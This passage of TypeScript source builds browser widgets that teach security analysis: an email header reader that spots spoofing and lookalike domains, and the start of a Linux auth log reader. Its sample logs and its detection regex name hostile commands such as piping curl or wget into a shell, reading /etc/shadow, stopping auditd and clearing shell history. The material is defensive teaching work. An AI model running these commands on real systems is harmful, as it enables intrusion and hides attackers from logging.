// More security widgets for ```explore blocks. All of them work on text the
// reader pastes or on built-in samples, in the page; nothing is sent anywhere.
//   mailhdr   email header reader: Received chain, SPF, DKIM, DMARC, lookalikes
//   authlog   Linux auth log reader: sshd, sudo, su, PAM, account changes
//   detect    detection rule tester: a Sigma-style rule against sample events
//   cvss      CVSS 4.0 and EPSS prioritiser: score, then a tier with a deadline
//   timeline  incident timeline builder: mixed logs and time zones in one order
import { ico } from './icons';
import { cvss4Score } from './vendor/cvss4-first.js';

const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
type Level = 'bad' | 'warn' | 'ok';
type Flag = { level: Level; text: string };
const flagList = (flags: Flag[]) =>
  `<ul class="ex-we-flags">${flags.map((f) => `<li class="${f.level}"><b>${ico(f.level === 'bad' ? 'close' : f.level === 'warn' ? 'priority' : 'circle')}</b> ${f.text}</li>`).join('')}</ul>`;
const presets = (labels: string[]) =>
  `<div class="ex-seg ex-presets" role="group" aria-label="Samples">${labels.map((l, i) => `<button type="button" data-i="${i}">${esc(l)}</button>`).join('')}</div>`;
function wirePresets(el: HTMLElement, load: (i: number) => void) {
  const btns = [...el.querySelectorAll<HTMLButtonElement>('.ex-presets [data-i]')];
  const pick = (i: number) => { btns.forEach((b) => b.classList.toggle('on', Number(b.dataset.i) === i)); load(i); };
  btns.forEach((b) => b.addEventListener('click', () => pick(Number(b.dataset.i))));
  return { pick, clear: () => btns.forEach((b) => b.classList.remove('on')) };
}

/* =====================================================================
   mailhdr: email header reader
   ===================================================================== */

const MAIL_SAMPLES: { label: string; text: string }[] = [
  {
    label: 'Supplier invoice',
    text: `Return-Path: <billing@northwind.example>
Received: from mail.northwind.example (mail.northwind.example [192.0.2.25])
	by mx1.contoso.example (Postfix) with ESMTPS id 4F2A91C0
	for <alice@contoso.example>; Tue, 22 Dec 2026 08:02:11 +0000 (UTC)
Received: from app03.internal (app03.internal [10.4.0.13])
	by mail.northwind.example (Postfix) with ESMTP id 9B1D2;
	Tue, 22 Dec 2026 08:02:09 +0000
Authentication-Results: mx1.contoso.example;
	spf=pass (sender IP is 192.0.2.25) smtp.mailfrom=northwind.example;
	dkim=pass header.d=northwind.example header.s=s2026;
	dmarc=pass (p=reject) header.from=northwind.example
From: Northwind Billing <billing@northwind.example>
To: alice@contoso.example
Subject: Invoice NW-20931 for December
Date: Tue, 22 Dec 2026 08:02:09 +0000
Message-ID: <20261222080209.9B1D2@mail.northwind.example>`,
  },
  {
    label: 'Lookalike domain',
    text: `Return-Path: <bounce-7Hq2@mailer.example>
Received: from out-12.mailer.example (out-12.mailer.example [198.51.100.77])
	by mx1.contoso.example (Postfix) with ESMTPS id 7C11E2A9
	for <alice@contoso.example>; Tue, 22 Dec 2026 09:41:52 +0000 (UTC)
Authentication-Results: mx1.contoso.example;
	spf=pass (sender IP is 198.51.100.77) smtp.mailfrom=mailer.example;
	dkim=pass header.d=mailer.example header.s=m1;
	dmarc=none header.from=n0rthwind.example
From: "Northwind Billing" <billing@n0rthwind.example>
Reply-To: northwind.payments@freemail.example
To: alice@contoso.example
Subject: URGENT: updated bank details for invoice NW-20931
Date: Tue, 22 Dec 2026 09:41:50 +0000
Message-ID: <a81c0f3e.7Hq2@mailer.example>`,
  },
  {
    label: 'Spoofed internal sender',
    text: `Return-Path: <bob@contoso.example>
Received: from relay.cheap-hosting.example (unknown [203.0.113.44])
	by mx1.contoso.example (Postfix) with ESMTP id 1D0B7F33
	for <alice@contoso.example>; Tue, 22 Dec 2026 16:58:03 +0000 (UTC)
Authentication-Results: mx1.contoso.example;
	spf=fail (203.0.113.44 is not allowed) smtp.mailfrom=contoso.example;
	dkim=none;
	dmarc=fail (p=none) header.from=contoso.example
Authentication-Results: relay.cheap-hosting.example; spf=pass smtp.mailfrom=contoso.example
From: "Bob Fischer (CFO)" <bob@contoso.example>
To: alice@contoso.example
Subject: Quick favour before I board - payment today
Date: Tue, 22 Dec 2026 16:57:41 +0000
Message-ID: <CAF19x2@relay.cheap-hosting.example>`,
  },
];

type Hdr = [string, string];
function parseHeaders(text: string): Hdr[] {
  const out: Hdr[] = [];
  for (const raw of text.replace(/\r/g, '').split('\n')) {
    if (/^[ \t]/.test(raw) && out.length) out[out.length - 1][1] += ' ' + raw.trim();
    else {
      const m = raw.match(/^([!-9;-~]+):\s*(.*)$/);
      if (m) out.push([m[1], m[2]]);
      else if (raw.trim() === '') { if (out.length) break; }
    }
  }
  return out;
}
const hdr = (h: Hdr[], name: string) => h.find(([k]) => k.toLowerCase() === name)?.[1] || '';
const hdrs = (h: Hdr[], name: string) => h.filter(([k]) => k.toLowerCase() === name).map(([, v]) => v);
const addrOf = (v: string) => (v.match(/<([^>]+)>/)?.[1] || v.match(/[\w.+-]+@[\w.-]+/)?.[0] || '').trim();
const domOf = (a: string) => (a.split('@')[1] || '').toLowerCase().replace(/[>\s].*$/, '');
const nameOf = (v: string) => (v.match(/^\s*"?([^"<]*?)"?\s*</)?.[1] || '').trim();
// "Organisational domain", simplified: the last two labels (enough for the samples
// and most .com/.org domains; real tools use the Public Suffix List).
const orgDom = (d: string) => d.split('.').slice(-2).join('.');
const skeleton = (d: string) => d.toLowerCase().replace(/rn/g, 'm').replace(/vv/g, 'w').replace(/0/g, 'o').replace(/[1|]/g, 'l').replace(/5/g, 's').replace(/3/g, 'e').replace(/-/g, '');
function editDistance(a: string, b: string) {
  const d = Array.from({ length: a.length + 1 }, (_, i) => [i, ...Array(b.length).fill(0)]);
  for (let j = 1; j <= b.length; j++) d[0][j] = j;
  for (let i = 1; i <= a.length; i++) for (let j = 1; j <= b.length; j++) d[i][j] = Math.min(d[i - 1][j] + 1, d[i][j - 1] + 1, d[i - 1][j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
  return d[a.length][b.length];
}
const lookalike = (d: string, known: string[]) =>
  known.find((k) => k && d !== k && orgDom(d) !== orgDom(k) && (skeleton(orgDom(d)) === skeleton(orgDom(k)) || editDistance(orgDom(d), orgDom(k)) <= 2));

function mailHdrExplorer(el: HTMLElement) {
  el.innerHTML = `
    <div class="ex-head">Email header reader <span class="muted">pick a sample or paste the headers of a message ("Show original" or "View source")</span></div>
    ${presets(MAIL_SAMPLES.map((s) => s.label))}
    <div class="ex-row"><label class="ex-field">your domain <input type="text" class="ex-mh-dom ex-wide-in" value="contoso.example" spellcheck="false"></label>
    <label class="ex-field">partners <input type="text" class="ex-mh-known ex-wide-in" value="northwind.example" spellcheck="false"></label></div>
    <textarea class="ex-we-in" rows="9" spellcheck="false" aria-label="Email headers"></textarea>
    <div class="ex-mh-out" aria-live="polite"></div>`;
  const ta = el.querySelector<HTMLTextAreaElement>('.ex-we-in')!;
  const domIn = el.querySelector<HTMLInputElement>('.ex-mh-dom')!;
  const knownIn = el.querySelector<HTMLInputElement>('.ex-mh-known')!;
  const out = el.querySelector<HTMLElement>('.ex-mh-out')!;

  function render() {
    const h = parseHeaders(ta.value);
    if (!h.length) { out.innerHTML = '<p class="muted">Paste headers: lines like "From: ...", "Received: ...", "Authentication-Results: ...".</p>'; return; }
    const mine = domIn.value.trim().toLowerCase();
    const known = [mine, ...knownIn.value.split(/[\s,]+/).map((s) => s.trim().toLowerCase()).filter(Boolean)];
    const from = hdr(h, 'from'), fromA = addrOf(from), fromD = domOf(fromA), disp = nameOf(from);
    const replyA = addrOf(hdr(h, 'reply-to')), replyD = domOf(replyA);
    const retA = addrOf(hdr(h, 'return-path')), retD = domOf(retA);
    const subject = hdr(h, 'subject');
    const flags: Flag[] = [];

    // Authentication-Results: trust only the one your own server added.
    const ars = hdrs(h, 'authentication-results');
    let auth: Record<string, string> = {};
    let trusted = '';
    for (const a of ars) {
      const id = a.split(';')[0].trim().toLowerCase();
      if (mine && (id === mine || id.endsWith('.' + mine))) { trusted = a; break; }
    }
    if (trusted) {
      for (const part of trusted.split(';').slice(1)) {
        const m = part.trim().match(/^(spf|dkim|dmarc)=(\w+)/i);
        if (m && !auth[m[1].toLowerCase()]) {
          auth[m[1].toLowerCase()] = m[2].toLowerCase();
          const props = part.match(/(smtp\.mailfrom|header\.d|header\.from|header\.i)=([^\s;]+)/gi) || [];
          for (const p of props) { const [k, v] = p.split('='); auth[m[1].toLowerCase() + ':' + k.toLowerCase()] = v.toLowerCase(); }
          const pol = part.match(/\bp=(\w+)/i); if (pol) auth['dmarc:p'] = pol[1].toLowerCase();
        }
      }
    }
    const others = ars.filter((a) => a !== trusted);
    if (!trusted && ars.length) flags.push({ level: 'warn', text: `No Authentication-Results header from <code>${esc(mine || 'your domain')}</code>. Only the verdict your own mail server added counts; set "your domain" to your server's name.` });
    if (others.length && trusted) flags.push({ level: 'warn', text: `${others.length} more Authentication-Results header(s) added by other servers (${others.map((o) => esc(o.split(';')[0].trim())).join(', ')}). Anyone can write such a header before sending; ignore them.` });

    const spf = auth.spf, dkim = auth.dkim, dmarc = auth.dmarc;
    const spfD = auth['spf:smtp.mailfrom'] ? domOf('x@' + auth['spf:smtp.mailfrom'].replace(/^.*@/, '')) : '';
    const dkimD = auth['dkim:header.d'] || '';
    if (dmarc === 'fail') {
      const p = auth['dmarc:p'];
      flags.push({ level: 'bad', text: `DMARC failed for <code>${esc(fromD)}</code>: neither SPF nor DKIM passed for that domain, so the From address is forged.${p === 'none' ? ' The policy is <b>p=none</b>, so the receiving server delivered it anyway: the domain owner should move to quarantine or reject.' : p ? ` Policy p=${esc(p)}.` : ''}` });
    } else if (dmarc === 'pass') {
      flags.push({ level: 'ok', text: `DMARC passed: <code>${esc(fromD)}</code> really sent this (SPF or DKIM passed and matches the From domain). It proves who sent it, not that the sender is who you think.` });
    } else if (dmarc === 'none' || (!dmarc && trusted)) {
      flags.push({ level: 'warn', text: `No DMARC result for <code>${esc(fromD)}</code>: that domain publishes no DMARC record, so nothing ties the From address to the passing checks. Large mailbox providers now insist on it: Gmail and Yahoo since 2024 and Outlook.com since May 2025 require senders of about 5,000 or more messages a day to pass SPF and DKIM and publish DMARC (at least p=none).` });
    }
    if (spf && spf !== 'pass') flags.push({ level: spf === 'fail' ? 'bad' : 'warn', text: `SPF ${esc(spf)} for <code>${esc(spfD || '?')}</code>: the connecting server is ${spf === 'softfail' ? 'probably not' : 'not'} allowed to send for that domain.` });
    if (spf === 'pass' && spfD && orgDom(spfD) !== orgDom(fromD)) flags.push({ level: 'warn', text: `SPF passed, but for <code>${esc(spfD)}</code>, not for the From domain <code>${esc(fromD)}</code>. Always ask: passed <i>for which domain</i>?` });
    if (dkim === 'pass' && dkimD && orgDom(dkimD) !== orgDom(fromD)) flags.push({ level: 'warn', text: `DKIM passed, but the signature is from <code>${esc(dkimD)}</code>, not <code>${esc(fromD)}</code>. Bulk mail services sign with their own domain.` });
    if (dkim && dkim !== 'pass') flags.push({ level: 'warn', text: `DKIM ${esc(dkim)}: no valid signature${dkim === 'fail' ? ' (the message changed after signing, or the key does not match)' : ''}.` });

    const look = fromD ? lookalike(fromD, known) : undefined;
    if (look) flags.push({ level: 'bad', text: `<code>${esc(fromD)}</code> looks like <code>${esc(look)}</code> but is a different domain (character swaps such as 0 for o, rn for m). This is the classic way around DMARC: attackers register a lookalike and send from it legitimately.` });
    if (fromD && mine && orgDom(fromD) === orgDom(mine) && dmarc !== 'pass') flags.push({ level: 'bad', text: 'The From address is in your own domain, but the message came from outside and failed authentication: a spoofed colleague. Common in payment fraud ("CEO fraud").' });
    if (replyD && orgDom(replyD) !== orgDom(fromD)) flags.push({ level: 'bad', text: `Replies go to <code>${esc(replyA)}</code>, a different domain from the sender. Whoever answers writes to the attacker.` });
    if (disp && /@/.test(disp) && domOf(disp) !== fromD) flags.push({ level: 'bad', text: `The display name contains an address (${esc(disp)}) that differs from the real one: mail apps often show only the name.` });
    if (disp && known.some((k) => k && new RegExp(`\\b${k.split('.')[0]}\\b`, 'i').test(disp)) && !known.some((k) => k && orgDom(fromD) === orgDom(k))) flags.push({ level: 'warn', text: `The display name "${esc(disp)}" uses a known company name, but the address is not in that company's domain.` });
    if (flags.some((f) => f.level !== 'ok') && /urgent|immediately|today|action required|suspend|verify|password|bank details|payment|wire|gift card|invoice/i.test(subject)) flags.push({ level: 'warn', text: `Pressure or money words in the subject ("${esc(subject)}"). Together with the findings above, that is the pattern of fraud.` });
    if (retD && fromD && orgDom(retD) !== orgDom(fromD) && !flags.some((f) => f.level === 'bad')) flags.push({ level: 'ok', text: `The bounce address (Return-Path, <code>${esc(retD)}</code>) differs from the From domain. That is normal for mailing services; DMARC alignment is what matters.` });
    if (!flags.some((f) => f.level !== 'ok')) flags.push({ level: 'ok', text: 'Nothing in the headers stands out. Still check the links and attachments, and whether the request itself makes sense.' });

    // Received chain: added top-down, so the oldest hop is at the bottom.
    const hops = hdrs(h, 'received').map((r) => {
      const fromM = r.match(/from\s+(\S+)(?:\s+\(([^)]*)\))?/i);
      const ip = (r.match(/\[(\d{1,3}(?:\.\d{1,3}){3}|[0-9a-f:]+)\]/i) || [])[1] || '';
      const by = (r.match(/\bby\s+(\S+)/i) || [])[1] || '';
      const date = r.includes(';') ? r.slice(r.lastIndexOf(';') + 1).trim() : '';
      const t = Date.parse(date.replace(/\s*\([^)]*\)\s*$/, ''));
      return { from: fromM?.[1] || '?', rdns: fromM?.[2] || '', ip, by, date, t };
    }).reverse();
    const priv = (ip: string) => /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.)/.test(ip);
    const hopRows = hops.map((x, i) => {
      const prev = i ? hops[i - 1].t : NaN;
      const delay = Number.isFinite(x.t) && Number.isFinite(prev) ? Math.round((x.t - prev) / 1000) + ' s' : '';
      const note = priv(x.ip) ? 'private address: inside the sender\'s network' : /unknown/.test(x.rdns) ? 'no reverse DNS name for this IP' : '';
      return `<tr><td>${i + 1}</td><td><code>${esc(x.from)}</code>${x.ip ? ` <code>${esc(x.ip)}</code>` : ''}</td><td><code>${esc(x.by)}</code></td><td>${esc(delay)}</td><td>${esc(note)}</td></tr>`;
    }).join('');
    const firstExternal = [...hops].reverse().find((x) => x.by && mine && x.by.toLowerCase().endsWith(mine));
    if (firstExternal) flags.push({ level: 'ok', text: `Your server <code>${esc(firstExternal.by)}</code> received it from <code>${esc(firstExternal.ip || firstExternal.from)}</code>. That hop is the one you can trust; every line below it was written by servers you do not control.` });

    const rows: [string, string, string][] = [
      ['From', from, 'The address the reader sees. Easy to forge; DMARC is what checks it.'],
      ['Reply-To', hdr(h, 'reply-to'), 'Where replies go, if set. A different domain from From is a warning sign.'],
      ['Return-Path', hdr(h, 'return-path'), 'The envelope sender (MAIL FROM), where bounces go. SPF checks this domain.'],
      ['Subject', subject, 'Free text chosen by the sender.'],
      ['Date', hdr(h, 'date'), 'Set by the sender\'s software. The Received times are more trustworthy.'],
      ['Message-ID', hdr(h, 'message-id'), 'A unique ID from the sending system; search for it in the mail gateway to find every copy of a campaign.'],
    ].filter((r) => r[1]) as [string, string, string][];
    const authTxt = trusted ? `SPF ${esc(spf || '-')}${spfD ? ' (' + esc(spfD) + ')' : ''} · DKIM ${esc(dkim || '-')}${dkimD ? ' (' + esc(dkimD) + ')' : ''} · DMARC ${esc(dmarc || '-')}${auth['dmarc:p'] ? ' (p=' + esc(auth['dmarc:p']) + ')' : ''}` : 'no trusted result';
    out.innerHTML = `
      <p class="ex-we-title"><b>Authentication</b> <span class="muted">${authTxt}</span></p>
      ${flagList(flags)}
      ${hops.length ? `<p class="ex-we-title"><b>Path</b> <span class="muted">oldest hop first (Received headers are added on top, so read them bottom-up)</span></p>
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>#</th><th>From</th><th>Received by</th><th>Delay</th><th>Note</th></tr></thead><tbody>${hopRows}</tbody></table></div>` : ''}
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Header</th><th>Value</th><th>What it means</th></tr></thead><tbody>
      ${rows.map(([k, v, m]) => `<tr><td><code>${esc(k)}</code></td><td class="ex-we-v">${esc(v)}</td><td>${esc(m)}</td></tr>`).join('')}
      </tbody></table></div>`;
  }
  const p = wirePresets(el, (i) => { ta.value = MAIL_SAMPLES[i].text; render(); });
  ta.addEventListener('input', () => { p.clear(); render(); });
  domIn.addEventListener('input', render);
  knownIn.addEventListener('input', render);
  p.pick(0);
}

/* =====================================================================
   authlog: Linux auth log reader
   ===================================================================== */

const AUTH_SAMPLES: { label: string; text: string }[] = [
  {
    label: 'Guessing, then a success',
    text: `Dec 23 03:12:01 web1 sshd[2101]: Invalid user admin from 203.0.113.7 port 50122
Dec 23 03:12:03 web1 sshd[2101]: Failed password for invalid user admin from 203.0.113.7 port 50122 ssh2
Dec 23 03:12:05 web1 sshd[2104]: Failed password for root from 203.0.113.7 port 50140 ssh2
Dec 23 03:12:08 web1 sshd[2107]: Invalid user oracle from 203.0.113.7 port 50161
Dec 23 03:12:09 web1 sshd[2107]: Failed password for invalid user oracle from 203.0.113.7 port 50161 ssh2
Dec 23 03:12:12 web1 sshd[2110]: Failed password for invalid user test from 203.0.113.7 port 50177 ssh2
Dec 23 03:12:15 web1 sshd[2113]: Failed password for bob from 203.0.113.7 port 50190 ssh2
Dec 23 03:12:18 web1 sshd[2116]: Failed password for bob from 203.0.113.7 port 50203 ssh2
Dec 23 03:12:21 web1 sshd[2119]: Accepted password for bob from 203.0.113.7 port 50219 ssh2
Dec 23 03:12:21 web1 sshd[2119]: pam_unix(sshd:session): session opened for user bob(uid=1002) by (uid=0)
Dec 23 03:13:40 web1 sudo:      bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/bash
Dec 23 03:20:02 web1 sshd[2119]: pam_unix(sshd:session): session closed for user bob`,
  },
  {
    label: 'sudo and a new account',
    text: `Dec 23 10:02:11 web1 sshd[3301]: Accepted publickey for alice from 10.10.99.15 port 51544 ssh2: ED25519 SHA256:Xq3vR0mN2c8pLb7Tz1yKfA
Dec 23 10:02:11 web1 systemd-logind[612]: New session 41 of user alice.
Dec 23 10:03:02 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx
Dec 23 10:15:47 web1 sudo:    carol : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/carol ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
Dec 23 10:16:05 web1 sudo:     dave : 3 incorrect password attempts ; TTY=pts/3 ; PWD=/home/dave ; USER=root ; COMMAND=/usr/bin/apt upgrade
Dec 23 10:21:30 web1 useradd[3412]: new group: name=svc-backup, GID=1005
Dec 23 10:21:30 web1 useradd[3412]: new user: name=svc-backup, UID=1005, GID=1005, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0
Dec 23 10:21:44 web1 usermod[3418]: add 'svc-backup' to group 'sudo'
Dec 23 10:22:10 web1 passwd[3421]: pam_unix(passwd:chauthtok): password changed for svc-backup
Dec 23 10:30:00 web1 su: (to root) alice on pts/0
Dec 23 10:30:00 web1 su: pam_unix(su:session): session opened for user root(uid=0) by alice(uid=1001)`,
  },
  {
    label: 'OpenSSH 9.8+ penalties',
    text: `2026-12-23T02:10:01.402115+01:00 web1 sshd-session[5120]: Invalid user ubuntu from 198.51.100.23 port 41288
2026-12-23T02:10:03.118934+01:00 web1 sshd-session[5120]: Failed password for invalid user ubuntu from 198.51.100.23 port 41288 ssh2
2026-12-23T02:10:05.552301+01:00 web1 sshd-session[5124]: Failed password for root from 198.51.100.23 port 41302 ssh2
2026-12-23T02:10:06.020417+01:00 web1 sshd[812]: drop connection #0 from [198.51.100.23]:41316 on [192.0.2.10]:22 penalty: failed authentication
2026-12-23T02:10:09.733805+01:00 web1 sshd[812]: drop connection #0 from [198.51.100.23]:41330 on [192.0.2.10]:22 penalty: failed authentication
2026-12-23T02:11:40.290144+01:00 web1 sshd[812]: drop connection #0 from [203.0.113.80]:55102 on [192.0.2.10]:22 penalty: connections without attempting authentication
2026-12-23T02:12:15.004781+01:00 web1 sshd[812]: drop connection #1 from [198.51.100.41]:60212 on [192.0.2.10]:22 MaxStartups`,
  },
  {
    label: 'A normal morning',
    text: `2026-12-23T08:00:01.120843+01:00 web1 CRON[1201]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)
2026-12-23T08:00:01.204411+01:00 web1 CRON[1201]: pam_unix(cron:session): session closed for user root
2026-12-23T08:41:09.552310+01:00 web1 sshd-session[1388]: Accepted publickey for alice from 10.10.99.15 port 50112 ssh2: ED25519 SHA256:Xq3vR0mN2c8pLb7Tz1yKfA
2026-12-23T08:41:30.018822+01:00 web1 sudo[1402]:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update
2026-12-23T08:55:12.778104+01:00 web1 sshd-session[1390]: Connection closed by 198.51.100.200 port 40022 [preauth]
2026-12-23T09:05:44.300177+01:00 web1 sshd-session[1388]: pam_unix(sshd:session): session closed for user alice`,
  },
];

type AuthEv = { time: string; prog: string; level: Level | ''; what: string; ip?: string; user?: string; kind?: string };
const SHELLS = /(^|\/)(bash|sh|zsh|dash|su)(\s|$)|\bsudo -i\b|\bsudo su\b/;
const SENSITIVE = /\/etc\/(shadow|sudoers)|visudo|useradd|usermod|passwd |authorized_keys|chattr|setenforce 0|systemctl (stop|disable) (auditd|rsyslog|systemd-journald)|history -c|curl .*\|\s*(ba)?sh|wget .*\|\s*(ba)?sh/;

function parseAuthLine(line: string): AuthEv | null {
  const m = line.match(/^(\w{3}\s+\d+\s+[\d:]+|\d{4}-\d\d-\d\d[T ][\d:.]+(?:Z|[+-]\d\d:?\d\d)?)\s+(\S+)\s+([\w.@-]+?)(?:\[\d+\])?:\s*(.*)$/);
  if (!m) return null;
  const [, time, , prog, msg] = m;
  const ev: AuthEv = { time, prog, level: '', what: 'Not a line this reader knows; read it yourself.' };
  let x: RegExpMatchArray | null;
  if ((x = msg.match(/^Accepted (\S+) for (\S+) from (\S+) port \d+/))) {
    Object.assign(ev, { kind: 'accept', user: x[2], ip: x[3], level: x[2] === 'root' || x[1] === 'password' ? 'warn' : 'ok',
      what: `Login succeeded for ${x[2]} from ${x[3]} with ${x[1] === 'publickey' ? 'an SSH key' : x[1] === 'password' ? 'a password' : x[1]}.${x[2] === 'root' ? ' Direct root login over SSH: set PermitRootLogin no.' : ''}${x[1] === 'password' ? ' Password logins can be guessed; keys with PasswordAuthentication no cannot.' : ''}` });
  } else if ((x = msg.match(/^Failed (\S+) for (invalid user )?(\S+) from (\S+) port/))) {
    Object.assign(ev, { kind: 'fail', user: x[3], ip: x[4], level: 'warn', what: `Wrong ${x[1]} for ${x[2] ? 'a user that does not exist, ' : ''}${x[3]}, from ${x[4]}.` });
  } else if ((x = msg.match(/^Invalid user (\S*) from (\S+)/))) {
    Object.assign(ev, { kind: 'invalid', user: x[1], ip: x[2], level: 'warn', what: `Someone at ${x[2]} tried the user name "${x[1]}", which does not exist here. Scanners try admin, test, oracle, ubuntu...` });
  } else if ((x = msg.match(/maximum authentication attempts exceeded for (invalid user )?(\S+) from (\S+)/))) {
    Object.assign(ev, { kind: 'fail', user: x[2], ip: x[3], level: 'warn', what: `Too many tries in one connection for ${x[2]} from ${x[3]} (MaxAuthTries).` });
  } else if ((x = msg.match(/^Connection closed by (?:authenticating user (\S+) |invalid user (\S+) )?(\S+) port \d+ \[preauth\]/))) {
    Object.assign(ev, { kind: 'preauth', ip: x[3], level: '', what: `${x[3]} disconnected before logging in. Alone it is noise from scanners; many of them is a scan.` });
  } else if ((x = msg.match(/^(?:Received disconnect|Disconnected) from (?:user (\S+) |invalid user (\S+) |authenticating user (\S+) )?(\S+)/))) {
    Object.assign(ev, { ip: x[4], what: `The SSH connection from ${x[4]} ended.` });
  } else if ((x = msg.match(/pam_unix\((\S+?):auth\): authentication failure;.*?rhost=(\S*)(?:\s+user=(\S+))?/))) {
    Object.assign(ev, { kind: x[1] === 'sshd' ? 'pamfail' : 'authfail', ip: x[2] || undefined, user: x[3], level: 'warn', what: `PAM refused a password for ${x[3] || 'an unknown user'} (service ${x[1]})${x[2] ? ' from ' + x[2] : ''}.` });
  } else if ((x = msg.match(/pam_unix\((\S+?):session\): session opened for user (\S+?)(?:\(uid=\d+\))? by (\S*?)(?:\(uid=(\d+)\))?$/))) {
    const svc = x[1];
    Object.assign(ev, { what: svc === 'cron' ? `A cron job started as ${x[2]}. Routine noise, unless the job itself is new.` : svc === 'su' ? `${x[3]} became ${x[2]} with su.` : `New ${svc} session for ${x[2]}.`, level: svc === 'su' && x[2] === 'root' ? 'warn' : '' });
  } else if ((x = msg.match(/pam_unix\((\S+?):session\): session closed for user (\S+)/))) {
    Object.assign(ev, { what: `The ${x[1]} session for ${x[2]} ended.` });
  } else if ((x = msg.match(/^New session \S+ of user (\S+?)\.?$/))) {
    Object.assign(ev, { what: `systemd-logind registered a login session for ${x[1]}.` });
  } else if (prog === 'sudo' && (x = msg.match(/^\s*(\S+) : user NOT in sudoers ;.*?COMMAND=(.*)$/))) {
    Object.assign(ev, { kind: 'sudodeny', user: x[1], level: 'bad', what: `${x[1]} tried sudo but may not use it, to run: ${x[2]}. Ask them why; on a server, also check how the account got a shell.` });
  } else if (prog === 'sudo' && (x = msg.match(/^\s*(\S+) : (\d+) incorrect password attempts? ;.*?COMMAND=(.*)$/))) {
    Object.assign(ev, { kind: 'sudofail', user: x[1], level: 'warn', what: `${x[1]} typed a wrong password ${x[2]} times for sudo (${x[3]}). Usually a typo; on an account that should not be at a keyboard, it is someone else.` });
  } else if (prog === 'sudo' && (x = msg.match(/^\s*(\S+) : .*?USER=(\S+) ; COMMAND=(.*)$/))) {
    const cmd = x[3];
    const shell = SHELLS.test(cmd), sens = SENSITIVE.test(cmd);
    Object.assign(ev, { kind: 'sudo', user: x[1], level: shell || sens ? 'warn' : 'ok',
      what: `${x[1]} ran as ${x[2]}: ${cmd}.${shell ? ' A whole root shell: from here on, sudo logs nothing about what was typed (auditd or session recording would).' : ''}${sens && !shell ? ' This touches accounts, logging or security settings.' : ''}` });
  } else if ((x = msg.match(/^\(to (\S+)\) (\S+) on/))) {
    Object.assign(ev, { kind: 'su', user: x[2], level: x[1] === 'root' ? 'warn' : '', what: `${x[2]} switched to ${x[1]} with su. With su there is no log of the commands that follow; prefer sudo.` });
  } else if ((x = msg.match(/new user: name=([^,]+), UID=(\d+)/))) {
    Object.assign(ev, { kind: 'newuser', user: x[1], level: x[2] === '0' ? 'bad' : 'warn', what: `A new account ${x[1]} (UID ${x[2]}) was created.${x[2] === '0' ? ' UID 0 is root: a second root account is a backdoor.' : ' Check that a ticket explains it.'}` });
  } else if ((x = msg.match(/new group: name=([^,]+)/))) {
    Object.assign(ev, { what: `A new group ${x[1]} was created (useradd does this for each new user).` });
  } else if ((x = msg.match(/add '([^']+)' to (?:shadow )?group '([^']+)'/))) {
    const admin = /^(sudo|wheel|admin|root|adm|docker|lxd)$/.test(x[2]);
    Object.assign(ev, { kind: admin ? 'admingroup' : undefined, user: x[1], level: admin ? 'bad' : '', what: `${x[1]} was added to the group ${x[2]}.${admin ? ' Membership of ' + x[2] + ' gives root (docker and lxd too, through their sockets).' : ''}` });
  } else if ((x = msg.match(/password changed for (\S+)/))) {
    Object.assign(ev, { user: x[1], level: '', what: `The password of ${x[1]} was changed.` });
  } else if ((x = msg.match(/FAILED SU \(to (\S+)\) (\S+)/)) || (x = msg.match(/pam_unix\(su:auth\): authentication failure/))) {
    Object.assign(ev, { kind: 'authfail', level: 'warn', what: 'A wrong password for su.' });
  } else if ((x = msg.match(/^drop connection #\d+ from \[([^\]]+)\]:\d+ on \[[^\]]+\]:\d+ (?:penalty: (.+)|(too many penalised addresses)|(?:past )?MaxStartups)$/))) {
    Object.assign(ev, x[2] || x[3]
      ? { kind: 'penalty', ip: x[1], level: 'ok', what: `sshd refused a new connection from ${x[1]} before it could try anything: ${x[3] ? 'so many addresses are serving penalties that sshd refuses new ones too' : `the address is serving a penalty for ${x[2]}`} (PerSourcePenalties, on by default since OpenSSH 9.8). The listener, sshd, logs this; the per-connection process is sshd-session.` }
      : { kind: 'maxstartups', ip: x[1], level: 'warn', what: `sshd dropped a connection from ${x[1]} because too many connections were waiting to log in at once (MaxStartups). A flood of half-open logins, or a burst of genuine ones after an outage.` });
  } else if (/^Server listening on/.test(msg)) {
    Object.assign(ev, { what: 'sshd started and is accepting connections.' });
  }
  return ev;
}

function authLogExplorer(el: HTMLElement) {
  el.innerHTML = `
    <div class="ex-head">Linux auth log reader <span class="muted">pick a sample or paste lines from /var/log/auth.log, /var/log/secure or journalctl</span></div>
    ${presets(AUTH_SAMPLES.map((s) => s.label))}
    <textarea class="ex-we-in" rows="9" spellcheck="false" aria-label="Log lines"></textarea>
    <div class="ex-al-out" aria-live="polite"></div>`;
  const ta = el.querySelector<HTMLTextAreaElement>('.ex-we-in')!;
  const out = el.querySelector<HTMLElement>('.ex-al-out')!;
  function render() {
    const evs = ta.value.split('\n').map((l) => l.trim()).filter(Boolean).map((l) => parseAuthLine(l));
    const ok = evs.filter(Boolean) as AuthEv[];
    if (!ok.length) { out.innerHTML = '<p class="muted">Paste syslog lines ("Dec 23 03:12:01 host sshd[2101]: ...") or journalctl -o short-iso output.</p>'; return; }
    const byIp: Record<string, { fail: number; users: Set<string>; accept: string[]; invalid: number; penalty: number }> = {};
    for (const e of ok) {
      if (!e.ip) continue;
      const s = (byIp[e.ip] ||= { fail: 0, users: new Set(), accept: [], invalid: 0, penalty: 0 });
      if (e.kind === 'penalty') s.penalty++;
      if (e.kind === 'fail' || e.kind === 'pamfail') { s.fail++; if (e.user) s.users.add(e.user); }
      if (e.kind === 'invalid') { s.invalid++; if (e.user) s.users.add(e.user); }
      if (e.kind === 'accept') s.accept.push(e.user || '?');
